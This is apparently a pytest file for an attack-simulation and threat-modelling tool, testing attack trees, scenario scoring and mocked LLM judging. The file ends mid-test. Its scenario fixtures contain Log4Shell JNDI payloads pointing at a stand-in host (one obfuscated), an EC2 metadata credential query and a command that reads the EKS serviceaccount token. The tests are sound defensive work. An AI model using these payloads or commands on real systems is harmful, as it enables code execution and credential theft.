from __future__ import annotations

from pathlib import Path

from fastapi.testclient import TestClient

from archsim.api.app import app
from archsim.models import (
    ArchitectureSpec,
    AssetType,
    InfraComponent,
    InfraEdge,
    NetworkZone,
)
from archsim.parsers import parse_architecture_text
from archsim.security.threat_model import analyze_topology_threat_model, build_attack_tree
from archsim.simulator.dsl import _build_llm_scenario_context


def _load_enterprise() -> ArchitectureSpec:
    return parse_architecture_text(
        Path("examples/enterprise_saas.yaml").read_text(encoding="utf-8"),
        fmt="topology",
        use_llm=False,
    )


def test_topology_threat_model_dfd_stride_and_zero_trust() -> None:
    ent = _load_enterprise()
    tm = analyze_topology_threat_model(ent)
    assert tm["zero_trust_score"] >= 80
    assert tm["stride_covered"] == 6
    assert tm["unmediated_crossings_count"] == 0
    assert tm["trust_boundary_crossings_count"] >= 5
    assert tm["dfd_summary"]["pep_controls"] >= 1
    assert tm["dfd_summary"]["pdp_identity_siem"] >= 1

    # Weak topology: public DB, no SIEM, direct internet/DMZ -> data crossing
    weak = ArchitectureSpec(
        name="WeakFlat",
        components=[
            InfraComponent(id="web", name="Web", type=AssetType.WEB_APP, zone=NetworkZone.DMZ, exposure="public"),
            InfraComponent(id="db", name="DB", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="public"),
        ],
        edges=[InfraEdge(source="web", target="db", protocol="tcp/5432", allowed_ports=[5432])],
    )
    weak_tm = analyze_topology_threat_model(weak)
    assert weak_tm["zero_trust_score"] < 40
    assert weak_tm["unmediated_crossings_count"] == 1
    assert weak_tm["stride"]["R"]["covered"] is False
    assert weak_tm["stride"]["I"]["covered"] is False
    assert weak_tm["recommendations"]


def test_attack_tree_and_or_structure_and_llm_context() -> None:
    ent = _load_enterprise()
    tree = build_attack_tree(ent, objective="S3 exfiltration via EKS IMDS", max_branches=6, lang="ko")
    assert tree["root_gate"] == "OR"
    assert tree["branch_count"] >= 3
    assert tree["minimal_cut_sets"]
    for br in tree["branches"]:
        assert br["gate"] == "AND"
        assert len(br["subgoals"]) >= 2
        for sg in br["subgoals"]:
            assert sg["mitre_technique"].startswith("T")
            assert sg["stride"] in ("S", "T", "R", "I", "D", "E")
            assert sg["precondition"]
            assert sg["postcondition"]

    ctx = _build_llm_scenario_context("S3 exfiltration via EKS IMDS", ent)
    assert "attack_tree" in ctx
    assert ctx["attack_tree"]["or_branches"]
    assert ctx["attack_tree"]["minimal_cut_sets"]


def test_threat_model_api_and_topology_scenario_payloads() -> None:
    ent = _load_enterprise()
    client = TestClient(app)

    r_tm = client.post(
        "/api/v1/threat-model/analyze",
        json={"architecture": ent.model_dump(mode="json"), "objective": "Exfiltrate RDS", "lang": "ko"},
    )
    assert r_tm.status_code == 200
    d_tm = r_tm.json()
    assert d_tm["topology_threat_model"]["zero_trust_score"] >= 80
    assert d_tm["attack_tree"]["branch_count"] >= 3

    r_topo = client.post(
        "/api/v1/topology/generate",
        json={"prompt": "AWS EKS SaaS with WAF, ALB, RDS, S3, Okta, Wazuh SIEM", "use_llm": False, "lang": "ko"},
    )
    assert r_topo.status_code == 200
    assert "threat_model" in r_topo.json()

    r_sc = client.post(
        "/api/v1/scenarios/compile",
        json={
            "prompt": "Web intrusion to S3 exfiltration",
            "architecture": ent.model_dump(mode="json"),
            "num_candidates": 1,
            "use_llm": False,
        },
    )
    assert r_sc.status_code == 200
    d_sc = r_sc.json()
    assert "attack_tree" in d_sc
    assert "threat_frameworks" in d_sc
    fw = d_sc["threat_frameworks"]
    assert fw["cyber_kill_chain"]["stages_total"] == 7
    assert fw["d3fend_countermeasures"]
    assert fw["attack_flow_v2"]["type"] == "bundle"
    assert any(o["type"] == "attack-flow" for o in fw["attack_flow_v2"]["objects"])

    # Wave 1: What-If Cut-Set simulation endpoint
    r_wi = client.post(
        "/api/v1/threat-model/what-if",
        json={
            "architecture": ent.model_dump(mode="json"),
            "hardened_components": ["prod_eks"],
            "lang": "ko",
        },
    )
    assert r_wi.status_code == 200
    wi = r_wi.json()["what_if"]
    assert wi["mitigated_branches"] >= 1
    assert wi["risk_reduction_pct"] > 0
    assert wi["applied_d3fend_controls"]


def test_blast_radius_depth_and_burst_scoring() -> None:
    from archsim.models import SimulationSummary
    from archsim.security.scoring import score_simulation_candidate
    from archsim.security.threat_model import map_technique_to_d3fend
    from archsim.security.verifier import VerificationReport

    assert any(d["id"] == "D3-CS" for d in map_technique_to_d3fend("T1552.005"))

    ent = _load_enterprise()
    tm = analyze_topology_threat_model(ent)
    assert tm["blast_radius_top"]
    assert tm["crown_jewel_min_hops"]

    # Shallow crown jewel triggers Defense-in-Depth violation
    shallow = ArchitectureSpec(
        name="ShallowCJ",
        components=[
            InfraComponent(id="edge_waf", name="WAF", type=AssetType.WAF, zone=NetworkZone.DMZ, exposure="public"),
            InfraComponent(id="prod_db", name="DB", type=AssetType.DATABASE, zone=NetworkZone.DATA, exposure="restricted", criticality="tier0_crown_jewel"),
        ],
        edges=[InfraEdge(source="edge_waf", target="prod_db", protocol="tcp/5432", allowed_ports=[5432])],
    )
    stm = analyze_topology_threat_model(shallow)
    assert stm["defense_in_depth_violations"]

    # Burst steps on okta_sso collapse into 1 logical hop -> high Cross-Node Hops score
    campaigns = [
        {
            "campaign_id": "c1",
            "tactics": ["Initial Access", "Credential Access", "Privilege Escalation", "Exfiltration"],
            "steps": [
                *[{"dst_component": "corp_okta", "event_type": "password_spray", "details": {"burst_total": 6}} for _ in range(6)],
                {"dst_component": "aws_iam", "event_type": "assume_role", "details": {"role_arn": "arn:x"}},
                {"dst_component": "prod_s3", "event_type": "s3_exfil", "details": {"bucket": "b"}},
            ],
        }
    ]
    summary = SimulationSummary(
        architecture_name=ent.name,
        scale_preset="tiny",
        duration_minutes=60,
        total_actors=25,
        threat_actors=1,
        benign_events=200,
        malicious_events=8,
        total_events=208,
        events_by_log_source={"idp_auth": 6, "iam_audit": 1, "storage_access": 1},
    )
    ok_rep = VerificationReport(passed=True, checks_total=6, checks_passed=6)
    sc = score_simulation_candidate(ent, summary, campaigns, ok_rep, ok_rep)
    path_metric = next(m for m in sc.metrics if m.key == "path_realism")
    assert path_metric.raw_ratio == 1.0


def test_parallel_best_of_n_and_fast_mode() -> None:
    import threading
    import time

    from archsim.llm.client import LLMConfig, OpenAICompatibleLLMClient
    from archsim.simulator.dsl import generate_scenarios_best_of_n

    ent = _load_enterprise()

    class _SlowParallelClient(OpenAICompatibleLLMClient):
        def __init__(self) -> None:
            self.cfg = LLMConfig(base_url="http://localhost:0/v1", api_key="test", model="mock")
            self.calls = 0
            self._lock = threading.Lock()

        def complete_json(self, system_prompt: str, user_prompt: str) -> dict:
            with self._lock:
                self.calls += 1
            time.sleep(0.25)
            step1 = {
                "source_component": "external",
                "target_component": "edge_waf",
                "movement_type": "initial_access",
                "movement_vector": "HTTPS/443 exploit",
                "log_source": "waf",
                "mitre_tactic": "Initial Access",
                "mitre_technique": "T1190",
                "event_type": "waf_probe",
                "action": "block",
                "outcome": "blocked",
                "severity": "high",
                "burst_count": 5,
                "delay_seconds": 0,
                "details": {"uri_path": "/api", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
            }
            step2 = {
                "source_component": "edge_waf",
                "target_component": "public_alb",
                "movement_type": "defense_evasion",
                "movement_vector": "Obfuscated HTTPS/443 bypass",
                "log_source": "http_access",
                "mitre_tactic": "Defense Evasion",
                "mitre_technique": "T1027",
                "event_type": "alb_bypass",
                "action": "GET /api",
                "outcome": "alert",
                "severity": "high",
                "delay_seconds": 5,
                "details": {"evasion_technique": "encoded", "uri_path": "/api", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
            }
            if "ADDITIONAL distinct" in system_prompt:
                return {"candidates": [{"id": "par_cand_2", "name": "Cand 2", "actor_category": "external_attacker", "steps": [step1, step2]}]}
            if "Purple-Team" in system_prompt:
                return {"judgments": []}
            return {"id": "par_cand_1", "name": "Cand 1", "actor_category": "external_attacker", "steps": [step1, step2]}

    # Balanced mode with real OpenAICompatibleLLMClient subclass runs primary + multi concurrently!
    par_client = _SlowParallelClient()
    t0 = time.perf_counter()
    _, par_rep, par_cands = generate_scenarios_best_of_n(
        "Web WAF probe",
        ent,
        num_candidates=2,
        quality_mode="balanced",
        llm_client=par_client,
        use_llm=True,
    )
    elapsed = time.perf_counter() - t0
    assert par_rep.passed is True
    assert len(par_cands) == 2
    assert par_client.calls == 3  # primary + multi (parallel) + judge
    # Sequential would be >= 0.75s (3 * 0.25s); parallel primary+multi finishes in ~0.50s
    assert elapsed < 0.68, f"Expected parallel speedup (<0.68s), got {elapsed:.3f}s"

    # Deep mode triggers 1-shot Critique-Polish Refine when Judge score is 95 (< 96.0 threshold)
    class _DeepRefineClient(OpenAICompatibleLLMClient):
        def __init__(self) -> None:
            self.cfg = LLMConfig(base_url="http://localhost:0/v1", api_key="test", model="mock")
            self.refine_seen = False
            self._judge_calls = 0
            self._lock = threading.Lock()

        def complete_json(self, system_prompt: str, user_prompt: str) -> dict:
            step = {
                "source_component": "external",
                "target_component": "edge_waf",
                "movement_type": "initial_access",
                "movement_vector": "HTTPS/443 exploit",
                "log_source": "waf",
                "mitre_tactic": "Initial Access",
                "mitre_technique": "T1190",
                "event_type": "waf_probe",
                "action": "block",
                "outcome": "blocked",
                "severity": "high",
                "delay_seconds": 0,
                "details": {"uri_path": "/api", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
            }
            if "ADDITIONAL distinct" in system_prompt:
                return {"candidates": [{"id": "deep_cand_2", "name": "Cand 2", "actor_category": "external_attacker", "steps": [step]}]}
            if "Purple-Team" in system_prompt:
                with self._lock:
                    self._judge_calls += 1
                    is_refine_judge = self._judge_calls >= 2
                if is_refine_judge:
                    return {
                        "judgments": [
                            {
                                "candidate_id": "deep_cand_1_refined",
                                "hop_progression_1_to_5": 5,
                                "movement_clarity_1_to_5": 5,
                                "causality_and_facts_1_to_5": 5,
                                "soc_triage_value_1_to_5": 5,
                                "topology_fit_1_to_5": 5,
                                "rationale": "Clean refined chain",
                                "critiques": [],
                                "improvement_hint": "",
                            }
                        ]
                    }
                return {
                    "judgments": [
                        {
                            "candidate_id": "deep_cand_1",
                            "hop_progression_1_to_5": 4,
                            "movement_clarity_1_to_5": 5,
                            "causality_and_facts_1_to_5": 5,
                            "soc_triage_value_1_to_5": 5,
                            "topology_fit_1_to_5": 5,
                            "rationale": "Minor critique",
                            "critiques": ["Clarify evasion detail"],
                            "improvement_hint": "Add evasion_technique field",
                        },
                        {
                            "candidate_id": "deep_cand_2",
                            "hop_progression_1_to_5": 3,
                            "movement_clarity_1_to_5": 3,
                            "causality_and_facts_1_to_5": 3,
                            "soc_triage_value_1_to_5": 3,
                            "topology_fit_1_to_5": 3,
                            "rationale": "Weaker candidate",
                            "critiques": ["Too thin"],
                            "improvement_hint": "Expand chain",
                        },
                    ]
                }
            if "judge_critiques" in user_prompt:
                self.refine_seen = True
                return {"id": "deep_cand_1_refined", "name": "Cand 1 Refined", "actor_category": "external_attacker", "steps": [step]}
            return {"id": "deep_cand_1", "name": "Cand 1", "actor_category": "external_attacker", "steps": [step]}

    deep_client = _DeepRefineClient()
    best_deep, deep_rep, deep_cands = generate_scenarios_best_of_n(
        "Web WAF probe",
        ent,
        num_candidates=2,
        quality_mode="deep",
        llm_client=deep_client,
        use_llm=True,
    )
    assert deep_rep.passed is True
    assert deep_client.refine_seen is True
    assert best_deep.id == "deep_cand_1_refined"
    assert deep_cands[0]["score"]["llm_judge_score"] == 100.0

    # API rejects removed 'fast' mode (422) and accepts 'balanced' / 'deep' with timing
    client = TestClient(app)
    r_bad = client.post(
        "/api/v1/scenarios/compile",
        json={
            "prompt": "Web intrusion to S3",
            "architecture": ent.model_dump(mode="json"),
            "quality_mode": "fast",
            "use_llm": False,
        },
    )
    assert r_bad.status_code == 422

    r_ok = client.post(
        "/api/v1/scenarios/compile",
        json={
            "prompt": "Web intrusion to S3",
            "architecture": ent.model_dump(mode="json"),
            "quality_mode": "balanced",
            "use_llm": False,
        },
    )
    assert r_ok.status_code == 200
    body = r_ok.json()
    assert body["quality_mode"] == "balanced"
    assert isinstance(body["generation_timing_ms"], float)
    assert body["generation_timing_ms"] >= 0.0


def test_s_inv_cred_and_100_rubric_score() -> None:
    from archsim.models import LogSourceType
    from archsim.security.scoring import score_scenario_candidate
    from archsim.security.verifier import verify_custom_scenario
    from archsim.simulator.dsl import CustomAttackScenario, CustomScenarioStep

    ent = _load_enterprise()

    # 1. Conflating EC2 IMDS with EKS IRSA AssumeRoleWithWebIdentity without serviceaccount token
    conflated = CustomAttackScenario(
        id="cred_conflation_bad",
        name="IMDS plus IRSA conflation",
        description="Mixes IMDS and AssumeRoleWithWebIdentity without reading SA token.",
        actor_category="external_attacker",
        steps=[
            CustomScenarioStep(
                source_component="external",
                target_component="edge_waf",
                movement_type="initial_access",
                movement_vector="Log4Shell probe over HTTPS/443",
                log_source=LogSourceType.WAF,
                mitre_tactic="Initial Access",
                mitre_technique="T1190",
                event_type="waf_jndi_probe",
                action="block",
                outcome="blocked",
                severity="high",
                details={"uri_path": "/api/login", "http_method": "GET", "dst_port": 443, "src_ip": "{client_ip}", "session_id": "{session_id}"},
            ),
            CustomScenarioStep(
                source_component="edge_waf",
                target_component="public_alb",
                movement_type="horizontal_lateral",
                movement_vector="Forwarded exploit over HTTPS/443",
                log_source=LogSourceType.HTTP_ACCESS,
                mitre_tactic="Execution",
                mitre_technique="T1059",
                event_type="imds_query",
                action="GET /latest/meta-data/iam/security-credentials/",
                outcome="success",
                severity="high",
                details={"uri_path": "/latest/meta-data/", "src_ip": "169.254.169.254", "dst_port": 443, "session_id": "{session_id}"},
            ),
            CustomScenarioStep(
                source_component="public_alb",
                target_component="prod_eks",
                movement_type="vertical_escalation",
                movement_vector="AssumeRoleWithWebIdentity via OIDC",
                log_source=LogSourceType.K8S_AUDIT,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.005",
                event_type="irsa_assume",
                action="sts:AssumeRoleWithWebIdentity",
                outcome="success",
                severity="critical",
                details={"role_arn": "arn:aws:iam::111122223333:role/eks-app", "session_id": "{session_id}"},
            ),
        ],
    )
    rep_bad = verify_custom_scenario(conflated, ent)
    cred_warns = [w for w in rep_bad.warnings if w.code == "S-INV-CRED"]
    assert any("conflates EC2 IMDS" in w.message for w in cred_warns)
    assert any("blocked step 1" in w.message for w in cred_warns)

    # 2. Clean external WAF -> ALB -> EKS -> IAM -> S3 scores 100.0 rubric with zero S-INV-CRED warnings
    clean = CustomAttackScenario(
        id="clean_log4shell_eks_iam_s3",
        name="Log4Shell WAF bypass to EKS IRSA IAM and S3 exfiltration",
        description="Clean external Log4Shell bypass through ALB into EKS IRSA token theft, IAM AssumeRoleWithWebIdentity, and S3 exfiltration.",
        actor_category="external_attacker",
        steps=[
            CustomScenarioStep(
                source_component="external",
                target_component="edge_waf",
                movement_type="initial_access",
                movement_vector="Raw Log4Shell JNDI probe over HTTPS/443",
                log_source=LogSourceType.WAF,
                mitre_tactic="Initial Access",
                mitre_technique="T1190",
                event_type="waf_jndi_blocked",
                action="block",
                outcome="blocked",
                severity="high",
                burst_count=5,
                burst_interval_seconds=2,
                produces_facts=["waf_rule_observed"],
                details={
                    "uri_path": "/api/login",
                    "http_method": "GET",
                    "user_agent": "${jndi:ldap://evil.invalid/a}",
                    "dst_port": 443,
                    "src_ip": "{client_ip}",
                    "session_id": "{session_id}",
                },
            ),
            CustomScenarioStep(
                source_component="edge_waf",
                target_component="public_alb",
                movement_type="defense_evasion",
                movement_vector="Obfuscated nested JNDI evasion bypass over HTTPS/443",
                log_source=LogSourceType.HTTP_ACCESS,
                mitre_tactic="Defense Evasion",
                mitre_technique="T1027",
                event_type="waf_evasion_forward",
                action="GET /api/login",
                outcome="alert",
                severity="high",
                produces_facts=["alb_forwarded_exploit"],
                details={
                    "evasion_technique": "obfuscated nested ${lower:j}ndi lookup bypass",
                    "uri_path": "/api/login",
                    "http_method": "GET",
                    "user_agent": "${${lower:j}ndi:ldap://evil.invalid/b}",
                    "dst_port": 443,
                    "src_ip": "{client_ip}",
                    "session_id": "{session_id}",
                    "user": "anonymous",
                },
            ),
            CustomScenarioStep(
                source_component="public_alb",
                target_component="prod_eks",
                movement_type="vertical_escalation",
                movement_vector="RCE in pod reading projected serviceaccount token",
                log_source=LogSourceType.K8S_AUDIT,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.007",
                event_type="eks_sa_token_read",
                action="exec cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token",
                outcome="alert",
                severity="critical",
                requires_facts=["alb_forwarded_exploit"],
                produces_facts=["irsa_jwt_token"],
                details={
                    "namespace": "prod",
                    "command_line": "cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token",
                    "dst_port": 443,
                    "src_ip": "10.0.10.25",
                    "user": "system:serviceaccount:prod:checkout-api",
                    "session_id": "{session_id}",
                },
            ),
            CustomScenarioStep(
                source_component="prod_eks",
                target_component="aws_iam",
                movement_type="horizontal_lateral",
                movement_vector="IRSA OIDC sts:AssumeRoleWithWebIdentity using projected token",
                log_source=LogSourceType.CLOUD_AUDIT,
                mitre_tactic="Lateral Movement",
                mitre_technique="T1078.004",
                event_type="sts_assume_role_web_id",
                action="sts:AssumeRoleWithWebIdentity",
                outcome="success",
                severity="critical",
                requires_facts=["irsa_jwt_token"],
                produces_facts=["temp_aws_creds"],
                details={
                    "role_arn": "{assumed_role_arn}",
                    "stolen_token": "{stolen_token}",
                    "query": "AssumeRoleWithWebIdentity",
                    "src_ip": "10.0.10.25",
                    "session_id": "{session_id}",
                },
            ),
            CustomScenarioStep(
                source_component="aws_iam",
                target_component="prod_s3",
                movement_type="objective_impact",
                movement_vector="Bulk s3:GetObject exfiltration using assumed IAM role",
                log_source=LogSourceType.STORAGE_ACCESS,
                mitre_tactic="Exfiltration",
                mitre_technique="T1530",
                event_type="s3_bulk_exfil",
                action="s3:GetObject",
                outcome="success",
                severity="critical",
                requires_facts=["temp_aws_creds"],
                details={
                    "bucket": "{bucket}",
                    "role_arn": "{assumed_role_arn}",
                    "src_ip": "10.0.10.25",
                    "session_id": "{session_id}",
                },
            ),
        ],
    )
    rep_clean = verify_custom_scenario(clean, ent)
    assert rep_clean.passed is True
    assert not [w for w in rep_clean.warnings if w.code == "S-INV-CRED"], rep_clean.warnings
    sc_score = score_scenario_candidate(
        clean,
        ent,
        rep_clean,
        prompt="Log4Shell EKS IAM S3",
    )
    assert sc_score.rubric_score == 100.0, sc_score.metrics


def test_internal_src_ip_normalization_judge_log_sources_and_rubric_refine() -> None:
    import ipaddress
    import json

    from archsim.llm.client import LLMConfig, OpenAICompatibleLLMClient
    from archsim.models import ActorCategory, LogSourceType
    from archsim.security.scoring import apply_llm_judge_to_scores, score_scenario_candidate
    from archsim.security.verifier import verify_custom_scenario
    from archsim.simulator.dsl import (
        CustomAttackScenario,
        CustomScenarioStep,
        _infer_missing_movement_fields,
        generate_scenarios_best_of_n,
    )

    ent = _load_enterprise()
    eks_ip = next(c.ip_address for c in ent.components if c.id == "prod_eks")
    assert eks_ip and ipaddress.ip_address(eks_ip).is_private

    # 1. _infer_missing_movement_fields rewrites public/{client_ip} on internal hops & sets session_id
    steps = [
        CustomScenarioStep(
            source_component="external",
            target_component="edge_waf",
            log_source=LogSourceType.WAF,
            mitre_tactic="Initial Access",
            mitre_technique="T1190",
            event_type="waf_probe",
            action="block",
            outcome="blocked",
            details={"uri_path": "/api", "http_method": "GET"},
        ),
        CustomScenarioStep(
            source_component="edge_waf",
            target_component="prod_eks",
            log_source=LogSourceType.K8S_AUDIT,
            mitre_tactic="Execution",
            mitre_technique="T1059",
            event_type="eks_exec",
            action="exec",
            outcome="alert",
            details={"src_ip": "198.51.100.23", "command_line": "id"},
        ),
        CustomScenarioStep(
            source_component="prod_eks",
            target_component="aws_iam",
            log_source=LogSourceType.CLOUD_AUDIT,
            mitre_tactic="Lateral Movement",
            mitre_technique="T1078.004",
            event_type="sts_assume",
            action="sts:AssumeRoleWithWebIdentity",
            outcome="success",
            details={"src_ip": "198.51.100.23", "role_arn": "arn:aws:iam::111122223333:role/app"},
        ),
        CustomScenarioStep(
            source_component="aws_iam",
            target_component="prod_s3",
            log_source=LogSourceType.STORAGE_ACCESS,
            mitre_tactic="Exfiltration",
            mitre_technique="T1530",
            event_type="s3_get",
            action="s3:GetObject",
            outcome="success",
            details={"src_ip": "{client_ip}", "bucket": "exports"},
        ),
        CustomScenarioStep(
            source_component="prod_eks",
            target_component="prod_rds",
            log_source=LogSourceType.DB_AUDIT,
            mitre_tactic="Collection",
            mitre_technique="T1213",
            event_type="rds_select",
            action="select",
            outcome="success",
            details={"src_ip": "10.30.99.77", "db_name": "app"},
        ),
    ]
    norm = _infer_missing_movement_fields(steps, ent, actor_category=ActorCategory.EXTERNAL_ATTACKER)
    assert norm[0].details["src_ip"] == "{client_ip}"
    assert norm[0].details["session_id"] == "{session_id}"
    assert norm[2].details["src_ip"] == eks_ip
    assert norm[2].details["session_id"] == "{session_id}"
    assert norm[3].details["src_ip"] == eks_ip
    assert norm[4].details["src_ip"] == "10.30.99.77"  # preserves valid private IP

    # 2. apply_llm_judge_to_scores includes log_sources per component
    captured_payload: dict = {}

    class _CaptureJudgeClient(OpenAICompatibleLLMClient):
        def __init__(self) -> None:
            self.cfg = LLMConfig(base_url="http://localhost:0/v1", api_key="test", model="mock")

        def complete_json(self, system_prompt: str, user_prompt: str) -> dict:
            captured_payload.update(json.loads(user_prompt))
            return {"judgments": []}

    sc_simple = CustomAttackScenario(
        id="judge_ls_check",
        name="Judge log sources check",
        description="Check log_sources in judge payload.",
        actor_category="external_attacker",
        steps=[norm[0]],
    )
    rep_simple = verify_custom_scenario(sc_simple, ent)
    sc_map = {sc_simple.id: score_scenario_candidate(sc_simple, ent, rep_simple, prompt="waf")}
    apply_llm_judge_to_scores(
        [{"candidate_id": sc_simple.id, "name": sc_simple.name, "steps": []}],
        sc_map,
        ent,
        llm_client=_CaptureJudgeClient(),
        use_llm=True,
    )
    eks_entry = next(c for c in captured_payload["components"] if c["id"] == "prod_eks")
    assert "log_sources" in eks_entry
    assert "k8s_audit" in eks_entry["log_sources"]

    # 3. deep mode triggers Refine when rubric_score < 96.0 (even if Judge gave 100.0 & 0 critiques)
    refine_payload_seen: dict = {}

    class _RubricRefineClient(OpenAICompatibleLLMClient):
        def __init__(self) -> None:
            self.cfg = LLMConfig(base_url="http://localhost:0/v1", api_key="test", model="mock")
            self._judge_n = 0

        def complete_json(self, system_prompt: str, user_prompt: str) -> dict:
            stalled_steps = [
                {
                    "source_component": "external",
                    "target_component": "edge_waf",
                    "movement_type": "initial_access",
                    "movement_vector": "HTTPS/443 probe",
                    "log_source": "waf",
                    "mitre_tactic": "Initial Access",
                    "mitre_technique": "T1190",
                    "event_type": "waf_p1",
                    "action": "block",
                    "outcome": "blocked",
                    "severity": "high",
                    "details": {"uri_path": "/a", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
                },
                {
                    "source_component": "edge_waf",
                    "target_component": "edge_waf",
                    "movement_type": "defense_evasion",
                    "movement_vector": "Obfuscated bypass",
                    "log_source": "waf",
                    "mitre_tactic": "Defense Evasion",
                    "mitre_technique": "T1027",
                    "event_type": "waf_p2",
                    "action": "allow",
                    "outcome": "alert",
                    "severity": "high",
                    "details": {"evasion_technique": "nested", "uri_path": "/a", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
                },
                {
                    "source_component": "edge_waf",
                    "target_component": "edge_waf",
                    "movement_type": "defense_evasion",
                    "movement_vector": "Obfuscated retry",
                    "log_source": "waf",
                    "mitre_tactic": "Defense Evasion",
                    "mitre_technique": "T1027",
                    "event_type": "waf_p3",
                    "action": "allow",
                    "outcome": "alert",
                    "severity": "high",
                    "details": {"evasion_technique": "encoded", "uri_path": "/a", "http_method": "GET", "session_id": "{session_id}", "src_ip": "{client_ip}"},
                },
            ]
            if "ADDITIONAL distinct" in system_prompt:
                return {"candidates": [{"id": "rubric_cand_2", "name": "C2", "actor_category": "external_attacker", "steps": stalled_steps}]}
            if "Purple-Team" in system_prompt:
                self._judge_n += 1
                cid = "rubric_cand_1_refined" if self._judge_n >= 2 else "rubric_cand_1"
                return {
                    "judgments": [
                        {
                            "candidate_id": cid,
                            "hop_progression_1_to_5": 5,
                            "movement_clarity_1_to_5": 5,
                            "causality_and_facts_1_to_5": 5,
                            "soc_triage_value_1_to_5": 5,
                            "topology_fit_1_to_5": 5,
                            "rationale": "Perfect judge",
                            "critiques": [],
                            "improvement_hint": "",
                        }
                    ]
                }
            if "rubric_weaknesses" in user_prompt:
                refine_payload_seen.update(json.loads(user_prompt))
                return {
                    "id": "rubric_cand_1_refined",
                    "name": "Refined",
                    "actor_category": "external_attacker",
                    "steps": [
                        stalled_steps[0],
                        {
                            **stalled_steps[1],
                            "target_component": "public_alb",
                            "log_source": "http_access",
                        },
                    ],
                }
            return {"id": "rubric_cand_1", "name": "C1", "actor_category": "external_attacker", "steps": stalled_steps}

    best_sc, _, _ = generate_scenarios_best_of_n(
        "WAF bypass",
        ent,
        num_candidates=2,
        quality_mode="deep",
        llm_client=_RubricRefineClient(),
        use_llm=True,
    )
    assert refine_payload_seen, "Expected deep mode to trigger Refine on rubric_weaknesses"
    assert any("path_realism" in w for w in refine_payload_seen["rubric_weaknesses"])
    assert best_sc.id == "rubric_cand_1_refined"


def test_audit_fixes_sim_keys_s_inv_cred_opt_cut_stix_and_judge_parity() -> None:
    import json

    from archsim.llm.client import LLMConfig, OpenAICompatibleLLMClient
    from archsim.models import LogSourceType, SimulationSummary
    from archsim.security.scoring import score_simulation_candidate
    from archsim.security.threat_model import (
        _compute_blast_radius_and_depth,
        analyze_scenario_threat_frameworks,
        simulate_attack_defense_what_if,
    )
    from archsim.security.verifier import VerificationReport, verify_custom_scenario
    from archsim.simulator.dsl import (
        CustomAttackScenario,
        CustomScenarioStep,
        generate_scenarios_best_of_n,
    )

    ent = _load_enterprise()
    ok_rep = VerificationReport(passed=True, checks_total=6, checks_passed=6, errors=[], warnings=[])

    # 1. score_simulation_candidate emits honest metric keys (not objective_and_crown_jewel)
    summary = SimulationSummary(
        architecture_name=ent.name,
        seed=1,
        duration_minutes=10,
        total_actors=10,
        total_events=100,
        benign_events=90,
        malicious_events=10,
        threat_actors=1,
        events_by_log_source={"waf": 40, "http_access": 40, "k8s_audit": 20},
    )
    campaigns = [
        {
            "tactics": ["Initial Access", "Execution", "Lateral Movement", "Exfiltration"],
            "steps": [
                {"dst_component": "edge_waf", "movement_vector": "HTTPS/443", "event_type": "p", "details": {"uri_path": "/a", "src_ip": "1.2.3.4"}},
                {"dst_component": "public_alb", "movement_vector": "HTTPS/443", "event_type": "f", "details": {"uri_path": "/a", "src_ip": "1.2.3.4"}},
            ],
        }
    ]
    sim_score = score_simulation_candidate(ent, summary, campaigns, ok_rep, ok_rep)
    metric_keys = [m.key for m in sim_score.metrics]
    assert metric_keys == [
        "path_realism",
        "kill_chain_progression",
        "vector_specificity",
        "telemetry_visibility",
        "signal_realism",
    ]
    assert "objective_and_crown_jewel" not in metric_keys
    assert "triage_and_correlation" not in metric_keys

    # 2. S-INV-CRED: succeeding IMDS + IRSA warns even WITH serviceaccount/token; blocked IMDS -> IRSA is allowed
    imds_ok_and_irsa = CustomAttackScenario(
        id="imds_ok_irsa",
        name="IMDS success plus IRSA",
        description="Both succeed.",
        actor_category="external_attacker",
        steps=[
            CustomScenarioStep(
                source_component="external",
                target_component="edge_waf",
                log_source=LogSourceType.WAF,
                mitre_tactic="Initial Access",
                mitre_technique="T1190",
                event_type="waf_hit",
                action="allow",
                outcome="alert",
                details={"uri_path": "/", "http_method": "GET", "waf_mode": "monitor_only"},
            ),
            CustomScenarioStep(
                source_component="edge_waf",
                target_component="public_alb",
                log_source=LogSourceType.HTTP_ACCESS,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.005",
                event_type="imds_ok",
                action="GET /latest/meta-data/",
                outcome="success",
                details={"src_ip": "169.254.169.254"},
            ),
            CustomScenarioStep(
                source_component="public_alb",
                target_component="prod_eks",
                log_source=LogSourceType.K8S_AUDIT,
                mitre_tactic="Credential Access",
                mitre_technique="T1552.007",
                event_type="sa_read",
                action="cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token",
                outcome="success",
                details={"command_line": "cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token"},
            ),
            CustomScenarioStep(
                source_component="prod_eks",
                target_component="aws_iam",
                log_source=LogSourceType.CLOUD_AUDIT,
                mitre_tactic="Lateral Movement",
                mitre_technique="T1078.004",
                event_type="irsa_ok",
                action="sts:AssumeRoleWithWebIdentity",
                outcome="success",
                details={"role_arn": "arn:aws:iam::111122223333:role/eks"},
            ),
        ],
    )
    rep_mix = verify_custom_scenario(imds_ok_and_irsa, ent)
    assert any(w.code == "S-INV-CRED" and "conflates EC2 IMDS" in w.message for w in rep_mix.warnings)

    imds_blocked_then_irsa = imds_ok_and_irsa.model_copy(
        update={
            "id": "imds_blk_irsa",
            "steps": [
                imds_ok_and_irsa.steps[0],
                imds_ok_and_irsa.steps[1].model_copy(update={"outcome": "blocked"}),
                imds_ok_and_irsa.steps[2].model_copy(
                    update={"movement_vector": "Alternate pivot reading projected serviceaccount token"}
                ),
                imds_ok_and_irsa.steps[3],
            ],
        }
    )
    rep_ok = verify_custom_scenario(imds_blocked_then_irsa, ent)
    assert not any(w.code == "S-INV-CRED" for w in rep_ok.warnings), rep_ok.warnings

    # 3. Exact Minimum Hitting Set (optimal_cut_set) achieves 100% risk_reduction_pct & corp_email Blast Radius >= 1
    tree = build_attack_tree(ent, objective="compromise crown jewels", max_branches=5)
